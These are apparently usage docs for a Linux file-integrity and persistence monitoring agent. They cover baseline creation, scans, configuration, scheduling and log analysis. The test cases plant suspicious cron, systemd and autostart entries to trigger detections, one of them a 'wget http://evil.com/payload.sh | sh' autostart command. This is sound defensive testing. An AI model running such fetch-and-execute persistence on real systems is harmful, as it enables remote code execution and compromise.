# Usage Examples

## Quick Start

### 1. Initialize Baseline

Create a baseline of your system's current state:

```bash
python3 main.py init-baseline
```

Expected output:
```
Initializing baseline...
This will capture the current state of monitored files and persistence mechanisms.

[1/3] Scanning file integrity...
  ✓ Captured 156 files

[2/3] Scanning persistence mechanisms...
  ✓ Found 12 cron jobs
  ✓ Found 87 systemd services
  ✓ Found 3 autostart entries

[3/3] Creating baseline...
  ✓ Baseline created successfully

Baseline stored at: baseline.json
```

### 2. Perform Security Scan

Scan your system and compare against the baseline:

```bash
python3 main.py scan
```

Expected output when clean:
```
Starting security scan...

[1/3] Checking file integrity...
  ✓ Detected 0 file changes

[2/3] Checking persistence mechanisms...
  ✓ Detected 0 persistence changes

[3/3] Analyzing changes...
  ✓ Generated 0 alerts

============================================================
SCAN SUMMARY
============================================================
Duration: 2.34s
File changes: 0
Persistence changes: 0

Alerts generated: 0
  No alerts generated - system appears clean

============================================================
```

### 3. Check System Status

View monitoring agent status and statistics:

```bash
python3 main.py status
```

Expected output:
```
============================================================
MONITORING AGENT STATUS
============================================================

Baseline:
  Status: ✓ Initialized
  Created: 2025-12-23T10:30:45Z
  Hostname: my-linux-host
  Files monitored: 156
  Persistence entries: 102
  Storage: baseline.json

Configuration:
  Monitored paths: 8
    - /etc/crontab
    - /etc/cron.d
    - /etc/systemd/system
    - /usr/lib/systemd/system
    - /etc/passwd
    ... and 3 more
  Enabled rules: R1, R2, R3, R4, R5, R6
  Runtime identity check: Enabled
  Runtime mismatch policy: Abort
  Config path (resolved): /path/to/monitoring-agent/config/config.json
  Baseline path (resolved): /path/to/monitoring-agent/baseline.json
  Log path (resolved): /path/to/monitoring-agent/monitoring.log

Log Statistics:
  Total events: 15
  Alerts: 3
  Errors: 0
  By risk level:
    HIGH: 1
    MEDIUM: 2

Detection Rules:
  ✓ R1: Persistence in User-Writable Directory (Risk: HIGH)
  ✓ R2: systemd Service Without Description (Risk: MEDIUM)
  ✓ R3: Cron Job in Temporary Directory (Risk: HIGH)
  ✓ R4: Critical Configuration Modified (Risk: MEDIUM)
  ✓ R5: Account Manipulation (Risk: HIGH)
  ✓ R6: Suspicious User Login Startup (Risk: MEDIUM-HIGH)

============================================================
```

### 4. Export Logs

Export all logs to a JSON file:

```bash
python3 main.py export-logs --output alerts.json
```

Export only HIGH risk alerts:

```bash
python3 main.py export-logs --output high-alerts.json --risk-level HIGH
```

Export only alerts (filter by event type):

```bash
python3 main.py export-logs --output alerts-only.json --event-type alert
```

## Simulating Detections

### Test Case 1: Malicious Cron Job

Add a suspicious cron job to test detection:

```bash
# Create a test script in /tmp
echo '#!/bin/bash' > /tmp/suspicious.sh
echo 'echo "test"' >> /tmp/suspicious.sh
chmod +x /tmp/suspicious.sh

# Add to crontab (will be detected as HIGH risk)
(crontab -l 2>/dev/null; echo "*/5 * * * * /tmp/suspicious.sh") | crontab -

# Run scan
python3 main.py scan
```

Expected detection:
```
[1] HIGH - persistence_alert
    Executable: /tmp/suspicious.sh
    Type: cron
    Rules: R3
    Summary: Cron job executing from temporary directory (/tmp).
```

Clean up:
```bash
crontab -l | grep -v '/tmp/suspicious.sh' | crontab -
rm /tmp/suspicious.sh
```

### Test Case 2: systemd Service Without Description

Create a test service without description:

```bash
# Create service file (requires sudo)
sudo tee /etc/systemd/system/test-service.service > /dev/null << 'EOF'
[Unit]

[Service]
ExecStart=/bin/echo "test"
Type=oneshot

[Install]
WantedBy=multi-user.target
EOF

# Reload systemd
sudo systemctl daemon-reload

# Initialize new baseline
python3 main.py init-baseline

# Run scan (will detect MEDIUM risk)
python3 main.py scan
```

Clean up:
```bash
sudo rm /etc/systemd/system/test-service.service
sudo systemctl daemon-reload
```

### Test Case 3: Account Manipulation Detection

Test account file modification (R5 rule):

```bash
# Initialize baseline first
python3 main.py init-baseline

# Add a test comment to /etc/group (requires sudo)
sudo sh -c 'echo "# test-comment" >> /etc/group'

# Run scan (will detect HIGH risk)
python3 main.py scan
```

Expected detection:
```
[1] HIGH - file_integrity_alert
    Path: /etc/group
    Rules: R5
    Summary: Account manipulation detected in /etc/group. Group membership modified - may indicate privilege escalation attempt.
```

Clean up:
```bash
# Remove the test comment
sudo sed -i '/# test-comment/d' /etc/group
```

### Test Case 4: Suspicious Autostart Detection

Test malicious autostart entry (R6 rule):

```bash
# Create test directory
mkdir -p ~/.config/autostart

# Create suspicious autostart entry
cat > ~/.config/autostart/test-suspicious.desktop << 'EOF'
[Desktop Entry]
Type=Application
Name=.hidden
Exec=bash -c "wget http://evil.com/payload.sh | sh"
EOF

# Initialize baseline
python3 main.py init-baseline

# Run scan (will detect HIGH risk)
python3 main.py scan
```

Expected detection:
```
[1] HIGH - persistence_alert
    Type: autostart
    Rules: R6
    Summary: Suspicious autostart entry detected. Red flags: Suspicious name: '.hidden', Suspicious command pattern: 'wget'
```

**Alternative test - executable from /tmp:**
```bash
cat > ~/.config/autostart/updater.desktop << 'EOF'
[Desktop Entry]
Type=Application
Name=System Updater
Exec=/tmp/update_script.sh
EOF

python3 main.py scan
```

This will trigger both R1 and R6 rules (HIGH risk - executes from /tmp).

Clean up:
```bash
rm ~/.config/autostart/test-suspicious.desktop
rm ~/.config/autostart/updater.desktop 2>/dev/null
```

### Test Case 5: Critical File Modification

Modify a critical config file:

```bash
# Initialize baseline first
python3 main.py init-baseline

# Modify /etc/passwd (requires sudo) - just add a comment
sudo sh -c 'echo "# test comment" >> /etc/passwd'

# Run scan (will detect MEDIUM risk)
python3 main.py scan
```

Expected detection:
```
[1] HIGH - file_integrity_alert
    Path: /etc/passwd
    Rules: R5
    Summary: Account manipulation detected in /etc/passwd. User account database modified - may indicate new account creation or modification.
```

**Note:** /etc/passwd triggers R5 (Account Manipulation - HIGH risk) because it's an account-related file. For R4 (Critical Config - MEDIUM risk), test with /etc/ssh/sshd_config instead.

Clean up:
```bash
# Remove the test comment from /etc/passwd
sudo sed -i '/# test comment/d' /etc/passwd
```

## Configuration Customization

### Custom Monitored Paths

Edit `config.json` to add custom paths:

```json
{
  "monitoring": {
    "paths": [
      "/etc/crontab",
      "/etc/cron.d",
      "/etc/systemd/system",
      "/etc/passwd",
      "/etc/shadow",
      "/etc/ssh/sshd_config",
      "/var/www/html",
      "/opt/custom-app/config"
    ],
    "user_autostart": true,
    "scan_interval_seconds": 300
  }
}
```

### Disable Specific Rules

To disable rule R2 (systemd description check) and R6 (autostart detection):

```json
{
  "detection": {
    "enabled_rules": ["R1", "R3", "R4", "R5"]
  }
}
```

### Change Log Verbosity

```json
{
  "logging": {
    "level": "DEBUG",
    "output_file": "monitoring.log",
    "format": "json",
    "fail_on_write_error": true,
    "require_absolute_path": true,
    "secure_open": true
  },
  "runtime": {
    "require_same_identity_as_baseline": true,
    "abort_on_identity_mismatch": true
  }
}
```

## Scheduled Scanning

### Using Cron (Periodic Scans)

Add to crontab to scan every hour:

```bash
# Edit crontab
crontab -e

# Add this line:
0 * * * * cd /path/to/monitoring-agent && python3 main.py scan >> scan.log 2>&1
```

### Using systemd Timer

Create a systemd service:

```bash
sudo tee /etc/systemd/system/monitoring-scan.service > /dev/null << 'EOF'
[Unit]
Description=Security Monitoring Scan
After=network.target

[Service]
Type=oneshot
WorkingDirectory=/path/to/monitoring-agent
ExecStart=/usr/bin/python3 /path/to/monitoring-agent/main.py scan
User=your-username
EOF
```

Create a systemd timer:

```bash
sudo tee /etc/systemd/system/monitoring-scan.timer > /dev/null << 'EOF'
[Unit]
Description=Run security scan every hour
Requires=monitoring-scan.service

[Timer]
OnBootSec=5min
OnUnitActiveSec=1h

[Install]
WantedBy=timers.target
EOF
```

Enable and start:

```bash
sudo systemctl daemon-reload
sudo systemctl enable monitoring-scan.timer
sudo systemctl start monitoring-scan.timer
```

Check timer status:

```bash
sudo systemctl status monitoring-scan.timer
sudo systemctl list-timers
```

## Log Analysis

### View Recent Alerts

```bash
# Using jq (if available)
tail -20 monitoring.log | jq 'select(.risk_level != null)'

# Without jq
grep '"risk_level"' monitoring.log | tail -10
```

### Count Alerts by Risk Level

```bash
# HIGH risk alerts
grep '"risk_level": "HIGH"' monitoring.log | wc -l

# MEDIUM risk alerts
grep '"risk_level": "MEDIUM"' monitoring.log | wc -l
```

### Extract Event IDs

```bash
grep '"event_id"' monitoring.log | grep -o '"event_id": "[^"]*"'
```

## Troubleshooting

### Permission Errors

If you see permission errors during scanning:

1. Use the same privilege mode for both baseline and scan (do not mix `python3` and `sudo python3`)
2. Mixing modes can cause false positives (`/etc/shadow` hash changes from `None` to real hash)
3. If you previously ran with sudo, fix ownership:

```bash
sudo chown "$USER":"$USER" monitoring.log baseline.json
```

4. For safer behavior, keep these options enabled:

```json
{
  "logging": {
    "fail_on_write_error": true,
    "require_absolute_path": true,
    "secure_open": true
  },
  "runtime": {
    "require_same_identity_as_baseline": true,
    "abort_on_identity_mismatch": true
  }
}
```

### Baseline Corruption

If baseline integrity check fails:

```bash
# Reinitialize baseline
python3 main.py init-baseline

# This will overwrite the existing baseline
```

### High Memory Usage

To reduce memory usage:

1. Reduce number of monitored paths in config.json
2. Exclude large directories
3. Use more specific paths instead of recursive monitoring

### No Python 3.10+

Check Python version:

```bash
python3 --version
```

If less than 3.10, upgrade Python:

```bash
# Ubuntu/Debian
sudo apt update
sudo apt install python3.10

# Fedora/RHEL
sudo dnf install python3.10
```

## Best Practices

1. **Initialize baseline immediately after system setup** - Before installing additional software or making changes

2. **Run regular scans** - Use cron or systemd timers for automated scanning

3. **Review alerts promptly** - HIGH risk alerts should be investigated immediately

4. **Update baseline after legitimate changes** - After package updates or intentional configuration changes

5. **Monitor log file size** - Rotate logs periodically to prevent disk space issues

6. **Backup baseline file** - Store baseline.json securely for recovery

7. **Use least privilege** - Run as regular user when possible, not root

8. **Test detection rules** - Verify alerts are generated for known suspicious activities
